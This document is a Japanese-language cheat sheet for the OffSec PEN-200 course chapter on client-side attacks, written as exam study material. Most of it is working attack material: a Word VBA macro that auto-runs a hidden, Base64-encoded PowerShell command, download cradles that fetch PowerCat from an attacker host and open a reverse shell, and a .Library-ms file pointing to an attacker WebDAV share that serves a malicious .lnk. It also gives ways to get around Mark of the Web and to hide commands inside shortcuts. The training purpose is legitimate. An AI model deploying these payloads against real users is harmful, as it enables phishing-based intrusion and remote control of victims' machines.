# OffSec PEN-200 第12章 クライアントサイド攻撃 チートシート

**キーワード**: `Client-side Attacks`, `Reconnaissance`, `Metadata`, `exiftool`, `Canarytokens`, `Pretext`, `MOTW (Mark of the Web)`, `Protected View`, `xfreerdp`, `NLA`, `VBA Macro`, `Wscript.Shell`, `PowerCat`, `.Library-ms`, `.lnk`, `WebDAV`, `WsgiDAV`

ペリメーター防御の強化に伴い、外部公開サービスへの直接攻撃だけでなく、ユーザーに悪意あるファイルを配送・実行させて内部ネットワークへの初期足場を獲得するクライアントサイド攻撃が重要となります。本章では、ターゲットの事前偵察から、Microsoft OfficeマクロおよびWindowsライブラリファイルを用いたコード実行までの実践手順を整理します。

---

## 1. ターゲットの偵察 (Target Reconnaissance)

クライアントサイド攻撃はペイロードがターゲット環境（OSや導入済みソフトウェア）に合致して初めて成立するため、事前偵察が不可欠です。

### 1.1. 情報収集 (Information Gathering)

ターゲットマシンと直接対話せずに導入済みソフトウェアやOSを推測するパッシブ手法と、Webサーバーからファイルを探索するアクティブ手法を使い分けます。

* **Googleドークによる公開ドキュメント検索（パッシブ）**:
  ターゲットのWebサイト上に公開されているPDF等のドキュメントを特定します。特定の部門や地域に絞る場合はキーワードを追加します。
  ```text
  site:example.com filetype:pdf
  ```
* **Gobusterによるファイル拡張子検索（アクティブ）**:
  Webサーバー上の特定拡張子（`pdf` 等）をブルートフォース探索します。ノイズが多くターゲット上にログが生成される点に留意します。`gobuster` に `-x` パラメータを指定して拡張子検索を実行します。
* **Exiftoolによるメタデータ解析**:
  取得した公開ドキュメントから `Author` タグ、作成日、使用ソフトウェア名とバージョン、クライアントのOSなどを抽出します。
  ```bash
  exiftool <TARGET_FILE>.pdf
  ```
  *注意点*: 古いドキュメントでは情報が陳腐化している場合や、部門ごとに使用ソフトウェアが異なる場合があります。

### 1.2. クライアントフィンガープリンティング

ルーティング不可能な内部ネットワーク上のターゲットから、OSやブラウザの種類を特定する手法です。

1. **メールアドレス収集**: `theHarvester` 等を用いて有望なターゲットのメールアドレスを事前に取得します。
2. **フィンガープリンティング手段の選定**:
   * **Canarytokens**: 追跡用リンクを生成して送信し、ターゲットがブラウザで開いた際のIPアドレス、OS、ブラウザ詳細情報、位置情報（Geo info）をHistoryページで確認します。リンク以外にWord文書、PDF、画像への埋め込みも可能です。
   * **その他のツール**: オンラインIPロガー（**Grabify**）や、JavaScriptフィンガープリンティングライブラリ（`fingerprint.js`）も利用できます。
3. **プリテキスト（口実）の設計と検証**:
   ターゲットの職務上の役割に合わせた自然な文脈（例：財務部門向けに請求書の誤りを強調表示したスクリーンショットリンクを送付する等）を用意します。
   * **環境不一致への対応**: 例えばHTA（HTML Application）攻撃はWindows上のInternet ExplorerやMicrosoft Edgeでの実行を想定しているため、フィンガープリンティングでMacOS上のChrome等が判明した場合は、別の攻撃ベクトルへ切り替えるか、「Internet ExplorerまたはMicrosoft Edgeでのみ閲覧可能」とプリテキストを変更します。
   * **AdBlockerの影響**: ターゲット側でAdBlockerが有効か無効かによって、フィンガープリンティングの結果に違いが生じる点に注意が必要です。

---

## 2. Microsoft Office の悪用 (Exploiting Microsoft Office)

### 2.1. 攻撃の準備と Mark of the Web (MOTW) 対策

メールプロバイダやスパムフィルターはOffice文書をデフォルトで遮断することが多く、さらにセキュリティ啓発トレーニングによりマクロ有効化への警戒心が高まっています。

* **配送経路の工夫**: 直接のメール添付が遮断される場合、口実を用いてダウンロードリンク経由で文書を提供する方法を検討します。
* **Mark of the Web (MOTW) と Protected View**:
  メールやダウンロードリンク経由で配送されたファイルには **MOTW** タグが付与されます。MOTW付きOffice文書は **Protected View** で開かれ、編集設定の無効化とともにマクロや埋め込みオブジェクトの実行がブロックされます（警告バーに `Enable Editing` が表示）。なお、デフォルトのマクロ動作変更後は、ユーザーが1回クリックしただけではマクロを実行できません。
* **MOTW付与の回避特性**:
  * **FAT32形式**: FAT32形式のデバイス上のファイルにはMOTWは追加されません。
  * **コンテナ形式での配送**: **7zip**、**ISO**、**IMG** などのコンテナファイル形式でファイルを提供することで、MOTWフラグの付与を回避することが可能です。

### 2.2. NLA有効環境へのRDP接続

Windows 11などのテスト用・作業用マシンへRDP接続する際、**Network Level Authentication (NLA)** がデフォルトで有効になっています。対象マシンがドメイン未参加の場合、`rdesktop` では接続できないため、非ドメイン参加マシンでもNLAをサポートする **`xfreerdp`** を使用します。

### 2.3. Microsoft Word マクロの悪用とリバースシェル

古いベクターである Dynamic Data Exchange (DDE) や Object Linking and Embedding (OLE) は現在そのままでは確実には機能しないため、VBA（Visual Basic for Applications）マクロを使用します。

#### マクロ作成・保存時の必須設定
1. **ファイル形式の選択**: 新しい `.docx` 形式はテンプレートを添付しない限りマクロを保存・永続化できないため、必ず **`.doc`** または **`.docm`** 形式で保存します。
2. **保存先ドキュメントの指定**: メニューバーの `View` タブ ＞ `Macros` から作成する際、Macro Name（例: `MyMacro`）を入力し、`Macros in` ドロップダウンで必ず現在のドキュメント（例: `Document1 (document)` や `mymacro`）を選択します。これを選ばないとグローバルテンプレートに保存され、他のマシンでマクロが実行されなくなります。

#### VBAマクロの構造と255文字制限の回避
VBAマクロは `CreateObject` を用いて Windows Script Host Shell オブジェクト（`Wscript.Shell`）をインスタンス化し、`Run` メソッドで `powershell.exe` 等のOSコマンドを実行します。

```vb
Sub MyMacro()
'
' MyMacro Macro
'
'
End Sub
```

* **PowerCatによるリバースシェル拡張**: Base64エンコードされたPowerShellダウンロードクレードルを用いて、PowerCatをダウンロードしリバースシェルを起動させます。
  ```powershell
  IEX(New-Object System.Net.WebClient).DownloadString('http://<Attacker.IP>/powercat.ps1');powercat -c <Attacker.IP> -p 4444 -e powershell
  ```
  - `powershell.exe -enc` はUTF-16LEでエンコードされた文字列を前提。各文字の後ろにnullバイト（\x00）が入るため、base64化した結果"A"が繰り返し現れるパターンになるのが特徴。
  - Kali上でpwshを使用  
  ```powershell
  $Text = "IEX(New-Object System.Net.WebClient).DownloadString('http://<攻撃者IP>/powercat.ps1');powercat -c <攻撃者IP> -p 4444 -e powershell"
  $Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
  [Convert]::ToBase64String($Bytes)
  ```
* **VBAの255文字制限への対処**: VBAのリテラル文字列には **255文字** の制限があるため、長いBase64エンコード済みPowerShellコマンドを単一の文字列リテラルとして埋め込むことはできません。この制限は変数に格納された文字列には適用されないため、`Dim` キーワードで文字列変数（例: `Str`）を宣言し、コマンドを複数行に分割して連結格納した上で実行します。
  - Pythonスクリプト:base64エンコードされた文字列を50文字ずつの小さなチャンクに分割し、それらをStr変数に連結。
  ```python
  str = "powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwA..."

  n = 50

  for i in range(0, len(str), n):
	print("Str = Str + " + '"' + str[i:i+n] + '"')
  ```
```vb
Sub AutoOpen()
    MyMacro
End Sub

Sub Document_Open()
    MyMacro
End Sub

Sub MyMacro()
    Dim Str As String
    
    Str = Str + "powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGU"
        Str = Str + "AdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAd"
        Str = Str + "AAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwB"
    ...
        Str = Str + "QBjACAAMQA5ADIALgAxADYAOAAuADEAMQA4AC4AMgAgAC0AcAA"
        Str = Str + "gADQANAA0ADQAIAAtAGUAIABwAG8AdwBlAHIAcwBoAGUAbABsA"
        Str = Str + "A== "

    CreateObject("Wscript.Shell").Run Str
End Sub
```
* **実行トリガー**: 保存後にドキュメントを開くとセキュリティ警告が表示され、被害者が **`Enable Content`** をクリックした時点でマクロが実行されます。

---

## 3. Windowsライブラリファイルの悪用 (Abusing Windows Library Files)

Officeマクロに対するセキュリティ製品の検知やGPO（グループポリシーオブジェクト）による制限が厳しい環境では、仮想コンテナである **Windowsライブラリファイル（`.Library-ms`）** を悪用した2段階のクライアントサイド攻撃が有効です。

### 3.1. 2段階攻撃の仕組み

1. **第1段階（`.Library-ms` の配送と開覧）**:
   WebDAV共有に接続するよう構成した `.Library-ms` ファイル（例: `config.Library-ms`）をメール等でターゲットに送付します。被害者がWindows Explorer上でこれをダブルクリックすると、リモート共有が通常のディレクトリのように開かれます。
  - `config.Library-ms`
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <name>@windows.storage.dll,-34582</name>
  <version>6</version>
  <isLibraryPinned>true</isLibraryPinned>
  <iconReference>imageres.dll,-1003</iconReference>
  <templateInfo>
  <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
  <searchConnectorDescription>
  <isDefaultSaveLocation>true</isDefaultSaveLocation>
  <isSupported>false</isSupported>
  <simpleLocation>
  <url>http://[Attacker.WebDAV.IP]</url>
  </simpleLocation>
  </searchConnectorDescription>
  </searchConnectorDescriptionList>
  </libraryDescription>
  ```

2. **第2段階（`.lnk` ショートカットの実行）**:
   WebDAV共有内に配置した悪意ある **`.lnk`** ショートカットファイル（例: `automatic_configuration.lnk`）を被害者にダブルクリックさせ、PowerShellリバースシェルを起動させます。直接Webリンクをメールで送る場合と異なり、`.lnk` のリンク先がスパムフィルターに事前解析されにくい利点があります。
   ```powershell
   powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://<Attacker.IP>:8000/powercat.ps1');powercat -c <Attacker.IP> -p 4444 -e powershell"
   ```

### 3.2. 攻撃者側インフラの構成と役割分担

Windowsライブラリファイル攻撃では、セキュリティ製品によるペイロード削除を防ぎつつファイル転送能力も維持するため、サーバーの役割を明確に分離します。

| コンポーネント | ツール・ポート例 | 役割・構成理由 |
| :--- | :--- | :--- |
| **WebDAVサーバー** | **WsgiDAV** (`/home/kali/webdav`) | 第1段階の `.Library-ms` が接続するリモート共有を提供し、`.lnk` ファイルを配置する。 |
| **HTTPサーバー** | Python3 Webサーバー（ポート `8000`） | `powercat.ps1` を配信する。書き込み可能なWebDAV共有上に置くとAV等に削除・隔離される恐れがあり、読み取り専用にするとターゲットからのファイル転送手段を失うため、あえて別サーバーで配信する。 |
| **リスナー** | **Netcat** (`4444` 番ポート) | `.lnk` 実行により起動したPowerShellリバースシェルを受信する。 |

### 3.3. ショートカット偽装トリック・配送・注意点

* **プロパティ表示範囲外へのコマンド押し出し**:
  ITリテラシーの高い被害者がショートカットのプロパティを確認する可能性がある場合、実行する悪意あるコマンドの後ろにデリミタと無害なコマンドを追加し、悪意ある部分をプロパティメニューの表示範囲外に押し出して無害に見せるトリックが有効です。
* **SMB共有を介した配送例（ラボ環境）**:
  ライブラリファイルをターゲット側のSMB共有（例: `\\<TARGET_IP>\share`）へアップロードして配送をシミュレートする場合、`smbclient` で `-c` パラメータを使用してファイルを配置します。
  ```bash
  smbclient //<TARGET_IP>/share -c "put config.Library-ms"
  ```
* **`.lnk` ファイルへのMOTW付与**:
  WindowsライブラリファイルをダブルクリックしてExplorer内で実行すると、その中の `.lnk` ファイルには **Mark of the Web (MOTW)** タグが付与される点に留意が必要です。

---

## 4. 攻撃ベクトル比較と試験対策まとめ

ターゲット環境や防御状況に応じて最適なクライアントサイド攻撃を選択するための比較表です。

| 攻撃手法 | 主な対象・前提条件 | 配送・実行メカニズム | 主な制限・回避上の留意点 |
| :--- | :--- | :--- | :--- |
| **HTA添付** | Windows ＋ IE / Microsoft Edge | メール添付等からブラウザコンテキストで実行 | Canarytokens等で事前にOSとIE/Edgeの有効性を確認する必要がある。 |
| **Wordマクロ** | Microsoft Office インストール環境 | `.doc` / `.docm` を開き `Enable Content` をクリック | 255文字制限は変数連結で回避。MOTW（Protected View）はコンテナ形式（7zip, ISO, IMG）等で回避検討。 |
| **ライブラリファイル** | Windows Explorer ＋ WebDAV接続 | `.Library-ms` でWebDAV共有を開き `.lnk` を実行 | `powercat.ps1` はWebDAVではなく別ポートのPython HTTPサーバーで配信。Explorer実行時 `.lnk` にMOTWが付与される。 |

### 試験・実戦向けチェックポイント

1. **偵察を先に行う**: 公開PDFのメタデータ（`exiftool`）や `Canarytokens` により、OSやブラウザ環境を確認してからペイロードを選定する。
2. **形式と保存先のミスを防ぐ**: Wordマクロは `.docx` ではなく `.doc` / `.docm` で保存し、`Macros in` で必ず現在のドキュメントを指定する。
3. **NLA対応のRDPクライアントを使う**: ドメイン未参加のWindowsマシンへRDP接続する際は、`rdesktop` ではなく `xfreerdp` を使用する。
4. **倫理的・法的境界線を守る**: ペネトレーションテストにおけるプリテキスト作成時は、従業員への脅迫や警察へのなりすましなど、倫理的・法的な境界線を越えないよう配慮する。
